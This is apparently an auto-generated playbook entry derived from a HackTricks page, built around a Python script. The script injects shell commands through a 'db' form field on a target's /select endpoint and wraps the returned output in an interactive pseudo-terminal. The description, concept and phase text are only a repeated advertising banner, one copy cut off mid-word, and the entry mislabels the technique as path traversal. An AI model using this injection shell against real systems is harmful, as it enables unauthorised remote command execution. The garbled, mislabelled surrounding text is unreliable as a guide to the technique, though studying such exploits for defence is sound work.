# Web Requests

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-849C6547F0C2BFCE`
> Repository: shishirsub10/hacktricks
> Original path: generic-methodologies-and-resources/python/web-requests.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/python/web-requests.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

\ Use Trickest to easily build and automate workflows powered by the world's most advanced community tools.\ Get Access Today: {% embed url="https://trickest.com/?utm_campaign=hacktrics&utm_medium=banner&utm_source=hacktricks" %} Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @hacktricks\_live. Share your hacking tricks by submitting PRs

## Concept

\ Use Trickest to easily build and automate workflows powered by the world's most advanced community tools.\ Get Access Today: {% embed url="https://trickest.com/?utm_campaign=hacktrics&utm_medium=banner&utm_source=hacktricks" %} Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @hacktricks\_live. Share your hacking tricks by submitting PRs

## Objective

Reproduce the documented solution for Web Requests and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Python cmd to exploit an RCE

## Tools

python, file

## Phases

### exploitation: Python cmd to exploit an RCE

\ Use Trickest to easily build and automate workflows powered by the world's most advanced community tools.\ Get Access Today: {% embed url="https://trickest.com/?utm_campaign=hacktrics&utm_medium=banner&utm_source=hacktricks" %} Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks s

```python
import requests
import re
from cmd import Cmd

class Terminal(Cmd):
    prompt = "Inject => "

    def default(self, args):
        output = RunCmd(args)
        print(output)

def RunCmd(cmd):
    data = { 'db': f'lol; echo -n "MYREGEXP"; {cmd}; echo -n "MYREGEXP2"' }
    r = requests.post('http://{target_ip}/select', data=data)
    page = r.text
    m = re.search('MYREGEXP(.*?)MYREGEXP2', page, re.DOTALL)
    if m:
        return m.group(1)
    else:
        return 1
    

term = Terminal()
term.cmdloop()
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `generic-methodologies-and-resources/python/web-requests.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/python/web-requests.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
